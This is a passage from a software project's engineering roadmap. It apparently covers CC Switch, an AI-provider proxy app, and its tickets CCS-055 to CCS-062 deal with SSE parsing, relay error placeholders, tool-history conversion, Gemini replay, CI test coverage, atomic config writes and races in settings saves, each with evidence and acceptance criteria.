(b) Add http_client::effective_upstream_proxy(target_url). It returns the explicit proxy, or else the env proxy (HTTPS_PROXY / https_proxy / ALL_PROXY, honoring NO_PROXY and reusing proxy_points_to_loopback to skip self-loops). Use it at forwarder.rs:1110 for both transport::send and select_transport. reqwest reads macOS and Windows system proxy settings internally, and they cannot be read from here, so: when no explicit proxy is set and a system proxy is active, select PooledReqwest. Losing exact header case is better than going direct.
(c) In send_request, when the original header cases are empty and a proxy is in effect, never use global_hyper_client. Either send through the raw tunnel with title-case headers, or return an error so the caller falls back to PooledReqwest.
Tests in tests/proxy_e2e.rs: (1) with HTTPS_PROXY pointing at a mock CONNECT proxy, the proxy must see the native Anthropic request; (2) an empty-header-case request with an explicit proxy must still go through the proxy.

**Acceptance criteria**

- [ ] With HTTPS_PROXY set and no explicit proxy, a native Anthropic request goes through a local CONNECT proxy (test)
- [ ] For the proxy URL http://user:p%40ss%231@host:8080, connect_via_proxy sends base64('user:p@ss#1')
- [ ] No code path sends upstream traffic directly while an explicit or system proxy is in effect

Sources: B2-03 (verified:confirmed)

### CCS-055 — Handle the final unterminated SSE event in converters and usage collection; unify SSE parsing

`fix` · **P1** · M2 · track D (Proxy correctness) · severity medium · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray partial · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B14 (e8fef3c90, b50f45561).

**Problem.** Case (a): the last event (finish_reason plus usage) is not followed by a blank line before the connection closes. Claude Code then gets a stream with no message_delta or message_stop, and Codex marks the turn incomplete (finish_reason forced to length) or failed. Case (b): a Chat upstream ignores stream:true and returns one JSON completion. Claude Code receives a 200 SSE response with zero events, and Codex gets 'Upstream Chat Completions stream ended before sending finish_reason'.

**Verification notes.** Both Chat stream converters split the body with take_sse_block, which needs a blank-line terminator, and neither processes what is left in the buffer at EOF. PR #1 changes only what happens next. In streaming.rs:762-782@pr1, a final chunk (or `data: [DONE]`) without a trailing blank line is never parsed and the client gets a `stream_truncated` error for a stream that actually completed. In streaming_codex_chat.rs:864-879@pr1 the same case either forces finish_reason=`length`, which reports an incomplete response that was really complete, or emits response.failed. A streaming request answered with a plain JSON chat.completion body (gateways that ignore stream:true) is still routed into these converters: handlers.rs:802@pr1 (`if is_stream || response.is_sse()`) and handlers.rs:1337@pr1 should_use_claude_transform_streaming. Because the body has no blank-line separators, all of it is residual and the client gets `stream ended before sending any content`. The building blocks already exist on PR #1: forwarder.rs:1251 buffers JSON for streaming requests, streaming_responses.rs:248-293 uses an EOF sentinel and replays JSON, and ir::anthropic::encode_response_as_stream (ir/anthropic.rs:388) and ir::stream::events_from_response (ir/stream.rs:240) exist.

**Evidence**

- `src-tauri/src/proxy/providers/streaming.rs:762` @pr1 — post-loop: residual buffer never parsed, emits stream_truncated
- `src-tauri/src/proxy/providers/streaming_codex_chat.rs:864` @pr1 — post-loop: residual ignored, forces finish_reason=length or response.failed
- `src-tauri/src/proxy/handlers.rs:802` @pr1 — JSON body for a stream request sent into the SSE converters
- `src-tauri/src/proxy/providers/streaming_responses.rs:248` @pr1 — reference: EOF sentinel and JSON replay pattern
- `src-tauri/src/proxy/providers/streaming.rs:290` @pr1 — loop drains only blank-line-terminated blocks (take_sse_block, sse.rs:51-58)
- `src-tauri/src/proxy/providers/streaming.rs:772` @pr1 — new in PR #1: EOF without finish_reason -> stream_truncated error event
- `src-tauri/src/proxy/providers/streaming_gemini.rs:787` @pr1 — new in PR #1: EOF without finishReason -> stream_truncated / max_tokens; loop at :611
- `src-tauri/src/proxy/response_processor.rs:956` @pr1 — EOF (None) branch ignores the leftover sse_buffer
- `src-tauri/src/proxy/sse.rs:101` @pr1 — SseBlockBuffer::remaining() exists but is #[allow(dead_code)]
- `src-tauri/src/proxy/response_processor.rs:424` @pr1 — should_collect = filter only

**Proposal.** At upstream EOF in both converters, if buffer.trim() is non-empty, append "\n\n" and run the normal take_sse_block path once before choosing between finalize and truncation. Also detect a JSON body: if no `data:` field has been seen and the trimmed buffer starts with `{`, decode it with ir::chat::decode_response and emit ir::anthropic::encode_response_as_stream or the Responses equivalent, following streaming_responses.rs:248-293. Alternatively, branch on Content-Type application/json in handlers.rs:802 and go through the non-stream transform plus the stream encoder. Tests for both converters: (1) a final chunk without a trailing blank line gives message_delta, message_stop or response.completed, not an error; (2) `data: [DONE]` at EOF with no newline; (3) a chat.completion JSON body for a stream:true request gives a valid SSE sequence.

**Also covers**

- I3-04: Parse the final unterminated SSE event in stream converters before flagging truncation
- I3-10: Collect usage from the final unterminated SSE event and always keep the first event
- B2-24: Route all SSE parsing through SseBlockBuffer and add multi-line data and bare-CR support

**Acceptance criteria**

- [ ] For both converters, a stream whose final event lacks the trailing blank line gives the same output as one that has it.
- [ ] A JSON chat.completion body produces a complete Anthropic / Responses event sequence with text, tool calls and usage.
- [ ] Garbage left in the buffer after a completed stream is ignored and no error is sent.
- [ ] For each converter, a fixture whose last event lacks the trailing blank line ends with the normal terminal event and usage
- [ ] Fixture with unterminated response.completed records the correct tokens
- [ ] The proxy contains one SSE event parser

Sources: B3-08 (verified:confirmed), I3-04 (finder-reported), I3-10 (finder-reported), B2-24 (verified:confirmed) · previous roadmap: PERF-06, PROV-18, TEST-15

### CCS-056 — Make Chat stream converters tolerant: null error placeholders, reasoning forms, refusal/legacy deltas

`fix` · **P1** · M2 · track D (Proxy correctness) · severity high · effort XL · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B14 (fce35ac5f, 3214b1bf2).

**Problem.** Every streamed Codex request routed through a one-api/new-api style relay configured as a Chat provider fails on its first chunk with error text 'null', even though the upstream is answering normally. Codex is unusable on these relays, which are common among CC Switch's users.

**Verification notes.** Main streaming_codex_chat.rs:777 treats a chunk as an error when `event: error` is set OR when `chunk.get("error").is_some()`. A normal content chunk that carries an `error: null` placeholder (a gateway quirk the PR #1 aggregator already models as C12/C18, handlers.rs:1607-1626@pr1) therefore ends the Codex stream with response.failed. Its message comes from extract_chat_sse_error's `error.to_string()` fallback (main :825) and reads literally `null`. This is unchanged on PR #1 at streaming_codex_chat.rs:837@pr1 and :884@pr1. PR #1 is inconsistent with itself: stream priming uses the tolerant pipeline/validate.rs:183 reportable_error, which ignores null and empty-message placeholders, so the first chunk passes priming and the converter then aborts. The Claude-side check PR #1 added, streaming.rs:141@pr1 upstream_chat_error, filters only `null`. Placeholders such as `{}`, `""`, `false` or `{"message":""}` still abort Claude Chat streams with message text `{}`, `""` or `false`. The non-stream aggregator (handlers.rs:1503 error_event_message) tolerates all of these, so streaming and non-streaming behave differently. No fixture covers an error placeholder.

**Evidence**

- `src-tauri/src/proxy/providers/streaming_codex_chat.rs:837` @pr1 — `chunk.get("error").is_some()` treats error:null as an error
- `src-tauri/src/proxy/providers/streaming_codex_chat.rs:884` @pr1 — extract_chat_sse_error falls back to error.to_string() (gives the text "null" or "{}")
- `src-tauri/src/proxy/providers/streaming.rs:141` @pr1 — upstream_chat_error tolerates only null; {} or an empty message still aborts the Claude stream
- `src-tauri/src/proxy/pipeline/validate.rs:183` @pr1 — reportable_error: the tolerant predicate to reuse
- `src-tauri/src/proxy/providers/streaming.rs:46` @pr1 — Delta: content/reasoning are Option<String> with alias reasoning_content (duplicate_field when both keys present; objects and arrays fail)
- `src-tauri/src/proxy/providers/streaming.rs:37` @pr1 — StreamChoice: no `message` fallback
- `src-tauri/src/proxy/providers/streaming.rs:302` @pr1 — each data: line is handled separately instead of joining a block's data lines
- `src-tauri/src/proxy/providers/streaming.rs:385` @pr1 — a shape-mismatched chunk is skipped whole, losing its text and finish_reason
- `src-tauri/src/proxy/providers/streaming.rs:789` @pr1 — map_stop_reason: function_call becomes tool_use with no block emitted
- `src-tauri/src/proxy/providers/streaming_codex_chat.rs:151` @pr1 — handle_chat_chunk reads only content, reasoning and tool_calls

**Proposal.** Move pipeline/validate.rs::reportable_error into a shared helper (e.g. ir::chat::chunk_error(event_name, &Value) -> Option<(message, type)>). A data-only chunk counts as an error only when `error` is a non-empty string, or an object with a non-empty message, detail, code or type. Keep `event: error` blocks as errors, but give them a generic message when the payload has no text. Call the helper from streaming_codex_chat.rs:837 and streaming.rs:141, and remove both `error.to_string()` fallbacks. Tests, each as a unit test plus a fixture under tests/fixtures/proxy/{codex_chat,anthropic_chat}: (1) content chunks carrying `"error":null` and `"error":{}` stream normally to completion; (2) `{"error":{"message":"boom","type":"x"}}` still produces response.failed or an Anthropic error event. The B3-06 residual (Claude stream aborting on `{}`) is covered by this ticket.

**Also covers**

- B3-03: Finish tolerant chunk parsing in streaming.rs: reasoning object/dual-key/reasoning_details forms, array content, message-shaped chunks
- B3-09: Handle streamed `refusal` and legacy `function_call` deltas in both Chat stream converters
- B3-18: Ignore empty Chat chunk ids so Codex response ids and call history stay consistent
- B3-05: Route the three Chat stream readers through one ir::chat chunk decoder (errors, reasoning, refusal, finish_reason, tool-call merging)

**Acceptance criteria**

- [ ] A stream where every chunk carries error:null (plus a variant with error:{}) completes with response.completed and the expected text.
- [ ] A chunk {error:{message:'quota exceeded'}} still produces response.failed with that message.
- [ ] event:error with a body that has no error key still fails, with a non-empty message.
- [ ] Fixtures for object-form reasoning, dual reasoning keys, array content, a message-shaped chunk, a missing tool index and null usage numbers each give the same text, thinking, tool_use and stop_reason as chat_sse_to_response_value + openai_to_anthropic on the same input.
- [ ] Fixtures for refusal, legacy function_call, two parallel calls without index, and an empty-id continuation give the same semantic result in streaming.rs, streaming_codex_chat.rs and the aggregator.
- [ ] A stream that starts with an empty-id prelude emits response.created and response.completed with the same non-placeholder id.
- [ ] handlers.rs no longer contains Chat chunk-parsing helpers; all four consumers call chat_chunk.

Sources: B3-02 (verified:confirmed), B3-03 (verified:confirmed), B3-09 (verified:confirmed), B3-18 (verified:confirmed), B3-05 (verified:confirmed) · previous roadmap: PROV-01, PROV-02, PROV-18, PROV-19, PROV-24, PROV-35

### CCS-057 — Fix Codex tool-history conversion: content arrays, orphan outputs, malformed arguments

`fix` · **P1** · M2 · track D (Proxy correctness) · severity high · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream fixed · depends on CCS-004

Ticket status (2026-12-16): **partial**. Orphan tool outputs, truncated arguments, parallel media grouping and big integers handled (B14). Remaining: pre-commit failover for unparsable non-truncated tool arguments (validate_buffered_success); product decision on canonicalizing pretty-printed string outputs.

**Problem.** Codex on a Chat provider (DeepSeek, Kimi, GLM, Qwen, OpenRouter) takes an MCP screenshot. The next request carries the image as a giant JSON string. The model cannot see it, token usage explodes, and large images overflow the context window, so every later turn of the session fails.

**Verification notes.** Main transform_codex_chat.rs:636 and :646 canonicalize a function_call_output or custom_tool_call_output whose `output` is a content array (input_text/input_image/input_file parts, as MCP and image-returning tools produce) into one JSON string in the role:tool message. Images reach the model as base64 text: large token cost, and the model cannot see them. Unchanged on PR #1 at transform_codex_chat.rs:623-640@pr1 (canonical_json_string at :633) and :642-655@pr1 (:650). PR #1's own Codex to Anthropic bridge already maps arrays to real blocks (transform_codex_anthropic.rs:708@pr1), and the Claude to Chat bridge moves media into a follow-up user message (transform.rs:617@pr1), so Codex to Chat is the remaining outlier. Upstream 6c9d444c8 fixes the media part with a new proxy/tool_media.rs that collects pending_media and flushes it as a user message after the tool messages. Upstream deliberately keeps canonicalizing string outputs for prompt-cache stability. The finding's sub-claim about canonicalized strings losing u64 precision is a low-value trade-off: serde_json here has only the preserve_order feature, and tool outputs rarely carry integers above 2^53. Effort is M, not S, because the media must be relocated after the tool block and gated by vision capability.

**Evidence**

- `src-tauri/src/proxy/providers/transform_codex_chat.rs:633` @pr1 — function_call_output array output -> canonical_json_string
- `src-tauri/src/proxy/providers/transform_codex_chat.rs:650` @pr1 — custom/other output items canonicalized whole
- `src-tauri/src/proxy/providers/transform.rs:617` @pr1 — reference: tool_result_to_chat_content (Claude to Chat equivalent)
- `src-tauri/src/proxy/providers/codex_chat_history.rs:201` @pr1 — restore miss keeps the orphan output item
- `src-tauri/src/proxy/providers/transform_codex_chat.rs:623` @pr1 — pushes role:tool without checking that a matching tool_call precedes it
- `src-tauri/src/proxy/providers/transform_codex_anthropic.rs:795` @pr1 — reference: drop_incomplete_tool_turns
- `src-tauri/src/proxy/providers/transform_codex_anthropic.rs:515` @pr1 — from_str error returns InvalidRequest
- `src-tauri/src/proxy/providers/transform_codex_anthropic.rs:522` @pr1 — non-object arguments return InvalidRequest
- `src-tauri/src/proxy/providers/transform.rs:674` @pr1 — parse_tool_call_arguments returns TransformError unless the output was truncated
- `src-tauri/src/proxy/providers/ir/anthropic.rs:123` @pr1 — resolve_tool_input propagates the error for the whole response

**Proposal.** Port upstream 6c9d444c8 (proxy/tool_media.rs), or reuse PR #1's transform.rs tool_result_to_chat_content logic. When `output` is an array: join input_text/output_text parts into the role:tool content, with a short placeholder such as `[image attached below]` when there is no text. Map input_image (image_url or file_id) and input_file into Chat image_url/file parts and collect them in pending_media. Push them as one user message after the contiguous run of tool messages (after flush_pending_tool_calls), so tool messages stay adjacent to their assistant tool_calls. Leave string outputs as they are (cache stability). Tests: an array output with text plus an image yields a tool message with the text and then a user message with an image_url data URL; a text-only array yields plain joined text (not JSON); a string output is byte-identical to today.

**Also covers**

- B3-11: Drop or convert orphan function_call_output items when Codex to Chat history restore misses
- B3-14: Degrade malformed historical tool-call arguments in Codex to Anthropic instead of failing the request
- P3-12: Make malformed tool-call JSON recoverable instead of a post-commit 422 with lost usage

**Acceptance criteria**

- [ ] An output array with input_text + input_image yields a tool message containing only the text and a following user message with one image_url part; no tool message contains base64.
- [ ] Tool messages for parallel calls stay contiguous after the assistant tool_calls message.
- [ ] A string output containing pretty-printed JSON or an integer above u64::MAX is forwarded unchanged.
- [ ] A request with only a function_call_output for an unknown call_id converts to messages with no role:tool entry, and the output content is kept as user text (or dropped with a logged warning).
- [ ] A history with a completed function_call whose arguments are truncated JSON (an opening brace with no closing brace) plus its output converts successfully; the pair is dropped or wrapped and a warning is logged.
- [ ] A malformed-args fixture either fails over pre-commit (failover on) or returns a valid Anthropic message (failover off)

Sources: B3-04 (verified:confirmed), B3-11 (verified:confirmed), B3-14 (verified:confirmed), P3-12 (finder-reported) · previous roadmap: PERF-38, PROV-14, PROV-15

### CCS-058 — Fix Gemini shadow replay overwriting turns and send enum tool schemas via parametersJsonSchema

`fix` · **P1** · M2 · track D (Proxy correctness) · severity high · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B15 (2389821ec, b2e66108a).

**Problem.** (a) Rewind/edit: turns A0, A1, A2 are recorded; the user edits the message that followed A0. The next request has one assistant message, so the window is [S(A2)] and A0 is replaced by A2, a reply to a discarded prompt. (b) Interleaved turns from subagents or side calls in the same session shift the window. Text-only assistant messages then receive another request's output, and tool_use messages whose id fell out of the window receive a different call's functionCall args and thoughtSignature. Either way the model silently reasons over a corrupted history (wrong prior answers or tool calls), and nothing is logged. Secondary: memory is bounded only by count (12,800 turns holding full args), and every request deep-clones a session under a process-wide lock.

**Verification notes.** convert_messages_to_contents (transform_gemini.rs:359-461@main, 362-483@pr1) takes the last N shadow turns, where N is the number of assistant messages in the request (372-376@pr1). For each assistant message it uses an exact tool-id match, otherwise the positional index (428-438), then replaces the client's content wholesale with shadow_parts(turn) (440-446). Nothing compares text or args. find_matching_shadow_turn_for_assistant_message falls back to the first turn that called a same-named tool (555-563@pr1). Every gemini_native response is recorded under ctx.session_id (handlers.rs:490 stream, 606 non-stream @pr1). That id is the _session_ suffix of metadata.user_id, which Claude Code's subagent and side-call requests to the same provider share, so interleaved turns shift the window. After a rewind, the discarded turns stay at the tail. The only alignment test (shadow_replay_aligns_to_latest_turns_after_client_truncation, 1715@pr1) assumes the client dropped the oldest tool-call turns. The secondary performance claim is fixed on PR #1: PROV-30 (e246f3a, d9e632d) stores Arc'd turns behind a read lock (gemini_shadow.rs:203-216@pr1). Still on PR #1: limits are count-only (200x64, gemini_shadow.rs:126), and turns are recorded even for generated session ids, which the request side never reads (body.rs:152-154@pr1).

**Evidence**

- `src-tauri/src/proxy/providers/transform_gemini.rs:372` @pr1 — window = last N shadow turns
- `src-tauri/src/proxy/providers/transform_gemini.rs:438` @pr1 — tool-id match, else positional
- `src-tauri/src/proxy/providers/transform_gemini.rs:445` @pr1 — client content replaced by shadow_parts without a content check
- `src-tauri/src/proxy/providers/transform_gemini.rs:555` @pr1 — name-only fallback
- `src-tauri/src/proxy/providers/gemini_schema.rs:135` @pr1 — enum whitelisted for any value type
- `src-tauri/src/proxy/providers/gemini_schema.rs:210` @pr1 — enum copied verbatim into parameters
- `src-tauri/src/proxy/providers/gemini_schema.rs:412` @pr1 — test expects an integer enum on the restricted channel; must be inverted

**Proposal.** In convert_messages_to_contents@pr1: (1) Drop positional_shadow_index. Use a shadow turn only when the message's tool_use ids match ids recorded in that turn, searching the full session snapshot rather than the last-N window. (2) When a turn matches, still convert the client's own content with convert_message_content_to_parts. Take only thoughtSignature and functionCall ids from the shadow (merge_thought_signatures_from_shadow already fills thought_signature_by_id). Stop substituting shadow_parts. (3) Never substitute text-only assistant messages; their signatures come from the PROV-11 envelope (merge_thought_signatures_from_envelope, 488). (4) Delete the name-only branch at 555-563. (5) In handlers.rs 490/606, pass the session only when ctx.session_client_provided, and consider a byte cap in GeminiShadowStore::record_assistant_turn. Tests: (a) rewind: 3 text turns recorded, request carries only A0 -> parts equal the client content; (b) an interleaved side-call turn leaves main text messages unchanged; (c) a tool_use with an unknown id is converted from client content; (d) existing signature-replay tests still pass.

**Also covers**

- B4-12: Send non-string enum tool schemas via parametersJsonSchema for Gemini

**Acceptance criteria**

- [ ] Rewind test: 3 recorded text turns, request containing only the first assistant message -> its parts equal the client content
- [ ] Interleaving test: an unrelated turn recorded between main turns leaves main text-only messages unchanged
- [ ] A tool_use whose id is not in the store is converted from client content, with no name-based substitution
- [ ] Existing thoughtSignature replay tests for matching tool ids still pass
- [ ] No shadow turn is recorded when session_client_provided is false
- [ ] An integer enum schema produces GeminiFunctionParameters::JsonSchema

Sources: B4-02 (verified:confirmed), B4-12 (verified:confirmed) · previous roadmap: PERF-38, PROV-11, PROV-13, PROV-27, PROV-30

### CCS-059 — Extend proxy e2e to Codex/Gemini, managed auth, timeouts and takeover lifecycle; run in CI

`improve` · **P1** · M2 · track D (Proxy correctness) · severity medium · effort XL · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **partial**. Proxy e2e and stream-quirk golden fixtures added (B17, B19). Remaining: a managed-auth resolver seam in pipeline/auth.rs for Copilot/Codex/xAI scenarios; codex_chat quirk goldens; quirks C5, C6, C10, C11, C13 need definitions.

**Problem.** PR1's riskiest new behaviour (timeouts, PROXY-41, cancellation, managed auth) and every integration port in this slice have no end-to-end safety net. The suite that does exist is not actually gating merges.

**Verification notes.** proxy_e2e.rs:7-10@pr1 states that managed-auth providers are not covered; the file has 18 tests, all saving providers under "claude" (291-294), and the only timeout test is stream_idle_timeout_ends_the_stream_with_an_error_event. The ubuntu CI log shows the lib test run ending with `3091 passed; 1 failed` (settings::tests::settings_file_keeps_sync_credentials_in_keychain) and `error: test failed, to rerun pass --lib` (job-124796494939.log:5831-5844), so the integration test binaries never ran. ci.yml:239@pr1 runs cargo test without --no-fail-fast.

**Evidence**

- `src-tauri/tests/proxy_e2e.rs:8` @pr1 — documents that managed-auth providers are not covered and that a resolver seam would be needed
- `src-tauri/tests/proxy_e2e.rs:291` @pr1 — only Claude-app providers are saved
- `src-tauri/tests/proxy_e2e.rs:1108` @pr1 — the only timeout test covers idle
- `.github/workflows/ci.yml:239` @pr1 — cargo test without --no-fail-fast
- `src-tauri/src/services/proxy/tests/lifecycle.rs:1` @pr1 — add partial-failure teardown, keep_state, busy-port startup and race tests
- `src-tauri/tests/scenario_takeover_failover.rs:1` @pr1 — extend the byte-exact round trip to every takeover app
- `src-tauri/src/proxy/testing.rs:415` @pr1 — 83 golden cases, none for the edges below
- `src-tauri/src/proxy/providers/ir/chat.rs:63` @pr1 — content_filter becomes refusal, untested by golden
- `src-tauri/src/proxy/providers/ir/gemini.rs:46` @pr1 — SAFETY/RECITATION become refusal; inlineData and executableCode parts dropped (L143-186)
- `src-tauri/src/proxy/providers/ir/anthropic.rs:96` @pr1 — text citations dropped when decoding

**Proposal.** Add --no-fail-fast (or a separate `cargo test --test proxy_e2e --test proxy_golden` step with `if: !cancelled()`), parametrize the harness by app type, and add an auth-resolver seam in pipeline/auth.rs to cover Copilot/Codex OAuth. Fix the failing settings keychain test first.

**Also covers**

- B1-22: Add lifecycle tests for takeover of every app, teardown, crash recovery and races
- P3-16: Add golden fixtures for lossy IR edges: filters, incomplete, citations, cache usage
- B3-17: Add Chat gateway-quirk fixtures and stream vs non-stream parity tests to the golden corpus

**Acceptance criteria**

- [ ] e2e covers the Codex and Gemini apps and each bridge, streaming and non-streaming
- [ ] First-byte, total-timeout and client-disconnect scenarios assert failover or cancellation and breaker state
- [ ] A managed-auth scenario runs via the seam
- [ ] CI shows proxy_e2e results for every PR
- [ ] claude, codex, gemini and grokbuild each have an enable/disable round-trip test asserting byte-equal restored live files
- [ ] At least one fixture per edge listed in the evidence
- [ ] At least one fixture for each C1-C18 quirk, plus [DONE]-only termination, a missing trailing blank line, a JSON body for stream:true, unsigned thinking and image tool results.

Sources: P3-15 (spot-checked:confirmed), B1-22 (verified:confirmed), P3-16 (finder-reported), B3-17 (verified:confirmed) · previous roadmap: PRODUCT-45, PROV-20, PROV-27, TEST-02, TEST-15, TEST-19, TEST-29

### CCS-060 — Unify file writes in one fs_util: Windows-safe atomic rename, fsync, symlink preservation

`fix` · **P1** · M2 · track E (Live config and local-data integrity) · severity medium · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray partial · upstream partial · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B08 (d40cb5a38).

**Problem.** On Windows, a transient file lock during a provider switch can delete ~/.claude/settings.json or ~/.codex/config.toml. Those files also hold user-owned content (MCP servers, hooks, permissions) that cc-switch merges in, and after the failure that content survives only in an oddly named tmp file. On every platform, failed writes leave `*.tmp.<nanos>` files next to user configs, and a crash right after the rename can leave an empty file on filesystems that do not order rename after data.

**Verification notes.** On main atomic_write calls remove_file(path) before rename on Windows (config.rs:333-338@main), only flush()es (320), and never removes the tmp file on error; write_codex_live_atomic reads _old_config but rolls back only auth.json (codex_config.rs:228-253@main). PR #1 (SEC-29/CFG-27) fixes the shared writer (TempFileGuard, sync_all, retrying rename_replace, parent fsync at config.rs:623-760@pr1) and journals both Codex files (codex_config.rs:236-292@pr1), but the OAuth stores still pre-delete on Windows with no fsync (copilot_auth.rs:1446-1449, codex_oauth_auth.rs:916-919@pr1). Cray adds tmp cleanup but keeps the pre-delete; upstream uses ReplaceFileW, but its OAuth stores still pre-delete (copilot_auth.rs:1298, codex_oauth_auth.rs:1911@upstream).

**Evidence**

- `src-tauri/src/proxy/providers/copilot_auth.rs:1446` @pr1 — Windows remove-then-rename, no sync_all
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:916` @pr1 — same pattern
- `src-tauri/src/config.rs:297` @main — atomic_write
- `src-tauri/src/config.rs:326` @main — fs::metadata follows the symlink to copy mode
- `src-tauri/src/config.rs:346` @main — rename(tmp, path) replaces the symlink itself
- `src-tauri/src/settings.rs:664` @main — truncate in place, 0600 on create only
- `src-tauri/src/proxy/providers/copilot_auth.rs:1245` @main — own tmp+rename with 0600
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:783` @main — copy of the copilot writer
- `src-tauri/src/proxy/providers/codex_oauth_auth.rs:950` @pr1 — snapshot -> await -> write with no save lock
- `src-tauri/src/proxy/providers/copilot_auth.rs:1639` @pr1 — same pattern

**Proposal.** On PR #1 only the OAuth token stores remain: route both through crate::config::atomic_write_secret (or rename_replace) instead of their hand-rolled cfg(windows) block.

**Also covers**

- X4-17: Preserve symlinked config files in atomic_write instead of replacing the link
- X4-19: Consolidate six divergent file-writing implementations into one fs_util module
- B4-09: Serialize OAuth store saves and make write_store_atomic durable (fsync, no remove-before-rename)
- B6-18: Write DB backups via temp file + rename and validate backup filenames as a single path component

**Acceptance criteria**

- [ ] No remove_file(destination) precedes rename in config.rs, copilot_auth.rs or codex_oauth_auth.rs
- [ ] Unit test: when rename fails (destination made a directory), the original content is intact and no *.tmp.* file remains
- [ ] Unit test: write_codex_live_atomic with a failing config.toml write restores auth.json and config.toml byte-for-byte
- [ ] sync_all() is called on the temp file before rename
- [ ] After atomic_write to a symlink, symlink_metadata(path).file_type().is_symlink() is still true and the target contains the new bytes
- [ ] No other tmp+rename implementation remains outside fs_util (grep)
- [ ] A stress test refreshing two accounts concurrently always leaves both latest refresh tokens on disk

Sources: X4-02 (spot-checked:confirmed), X4-17 (finder-reported), X4-19 (finder-reported), B4-09 (verified:confirmed), B6-18 (verified:confirmed) · previous roadmap: DB-10, PRODUCT-67, PROV-09, SEC-34

### CCS-061 — Make settings.json tolerant of unknown values and stop overlapping full-object saves reverting fields

`fix` · **P1** · M2 · track E (Live config and local-data integrity) · severity medium · effort M · applies to `main`

Status: main **not-checked** · PR #1 **not-checked** · cray not-checked · upstream not-checked

Ticket status (2026-12-16): **done**. Done in B18 (4501aaba0, 98e640aec, 99f11bb17).

**Problem.** (1) The Settings page is open when a proxy failover (or tray switch) sets current_provider_claude=B. provider-switched events do not invalidate ['settings'] and window focus does not change. The user flips any auto-saved toggle, and save_settings writes currentProviderClaude=A back. The effective current provider, used for non-failover routing and shown in the UI, silently reverts to the provider that just failed. (2) If update_settings interleaves with mutate_settings, memory and settings.json end up different, and whichever change lost on disk is gone after restart.

**Verification notes.** update_settings runs `save_settings_file(&new_settings)?;` and only then acquires `settings_store().write()` and swaps, so a concurrent mutate_settings can run between the file write and the swap. save_settings (commands/settings.rs:62) is a full replace built from the frontend cache. autoSaveSettings and saveSettings spread the whole form state, including currentProviderClaude/Codex/Gemini/... ProviderForm, UsageScriptModal and FirstRunNoticeDialog spread the cached settings object, including s3Sync status. merge_settings_for_save restores only the WebDAV password, the S3 secret and local_migrations.

**Evidence**

- `src-tauri/src/settings.rs:750` @main — update_settings writes settings.json before taking the write lock
- `src-tauri/src/settings.rs:760` @main — mutate_settings clones, saves and swaps under the lock
- `src-tauri/src/settings.rs:980` @main — set_current_provider (failover hot switch, tray) writes current_provider_* via mutate_settings
- `src-tauri/src/commands/settings.rs:13` @main — merge_settings_for_save preserves only secrets and local_migrations
- `src-tauri/src/services/skill.rs:28` @pr1 — SyncMethod strict enum
- `src-tauri/src/services/skill.rs:41` @pr1 — SkillStorageLocation strict enum
- `src-tauri/src/settings.rs:496` @pr1 — fields deserialized strictly
- `src-tauri/src/settings.rs:747` @pr1 — whole-file fallback to defaults on any field error
- `src/components/settings/SettingsPage.tsx:271` @pr1 — handleAutoSave
- `src/hooks/useSaveSettings.ts:40` @pr1 — full-snapshot save, no queue

**Proposal.** Implement update_settings through mutate_settings so the file write happens under the lock. Turn save_settings into a merge: backend-owned fields (current_provider_*, local_migrations, sync status, migration flags) stay server-authoritative unless the payload explicitly changes them. Alternatively, have the frontend send only the changed keys. Invalidate ['settings'] on provider-switched and after backend settings mutations, for example via a settings-changed event.

**Also covers**

- B6-04: Make settings.json enums tolerant so one unknown value does not reset all settings to defaults
- F3-15: Serialize settings autosaves (or send patches) so overlapping saves cannot lose or resurrect changes

**Acceptance criteria**

- [ ] Rust test: concurrent update_settings and set_current_provider leave settings.json and the in-memory store identical
- [ ] Rust test: save_settings with a stale currentProviderClaude keeps the stored value
- [ ] Frontend test: a provider-switched event invalidates the ['settings'] query
- [ ] Test: a truncated settings.json is renamed to *.corrupt-*, and the original bytes still exist after startup migrations run.
- [ ] Two autosaves fired back-to-back are applied in order (test with a delayed mock save)

Sources: X2-04 (finder-reported), B6-04 (verified:confirmed), F3-15 (verified:partially) · previous roadmap: CMD-41, FE-UI-01

### CCS-062 — Harden Codex journal recovery: locked path only, check current content, cover catalog/auth

`fix` · **P1** · M2 · track E (Live config and local-data integrity) · severity medium · effort S · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B18 (4c0a597ef, 98e640aec, 99f11bb17).

**Problem.** Thread A is switching Codex to provider B: the journal is written, the new auth.json is renamed into place, and the config.toml write is pending. At that moment the UI opens the edit dialog and calls read_live_provider_settings. Thread B finds the journal, restores the old auth.json and config.toml, and deletes the journal. Thread A then writes B's config.toml. The result is old auth.json with the new config.toml, which is exactly the mismatched state CFG-27 set out to prevent. There is no journal left to repair it, and the switch reports success.

**Verification notes.** CodexAdapter::read_live calls recover_codex_live_journal (adapters/codex.rs:37-42@pr1), which restores both files from the journal and deletes it (codex_config.rs:216-231@pr1). read_live_provider_settings (commands/provider.rs:522-529@pr1) reaches it through ProviderService::read_live_settings -> adapter_for(..).read_live() (services/provider/live.rs:1070-1071) with no switch lock. write_codex_live_atomic writes the journal, then auth.json, then config.toml (codex_config.rs:270-292), so a concurrent read can roll back auth.json and delete the journal in between. Startup recovery already exists (lib.rs:1547, 1784@pr1).

**Evidence**

- `src-tauri/src/adapters/codex.rs:40` @pr1 — read_live calls recover_codex_live_journal
- `src-tauri/src/commands/provider.rs:524` @pr1 — read_live_provider_settings: no switch lock
- `src-tauri/src/codex_config.rs:216` @pr1 — recover restores both files, then deletes the journal
- `src-tauri/src/codex_config.rs:277` @pr1 — auth write then config write while the journal exists
- `src-tauri/src/codex_config.rs:257` @pr1 — journal stores old content via from_utf8_lossy
